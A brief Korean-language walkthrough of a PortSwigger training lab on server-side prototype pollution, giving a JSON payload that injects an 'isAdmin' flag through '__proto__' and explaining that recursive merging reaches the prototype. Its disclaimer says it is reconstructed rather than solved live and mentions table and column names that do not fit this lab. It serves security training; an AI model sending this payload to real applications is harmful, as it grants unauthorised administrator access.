# 서버 측 프로토타입 오염을 통한 권한 상승

- 원문: [Lab](https://portswigger.net/web-security/prototype-pollution/server-side/lab-privilege-escalation-via-server-side-prototype-pollution)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

서버 측 프로토타입 오염으로 권한 상승.

## 풀이

JSON 입력에 `__proto__`로 권한 플래그를 주입.

```
{"__proto__":{"isAdmin":true}}
```

## 포인트

- 서버의 재귀 병합이 prototype에 반영됨.
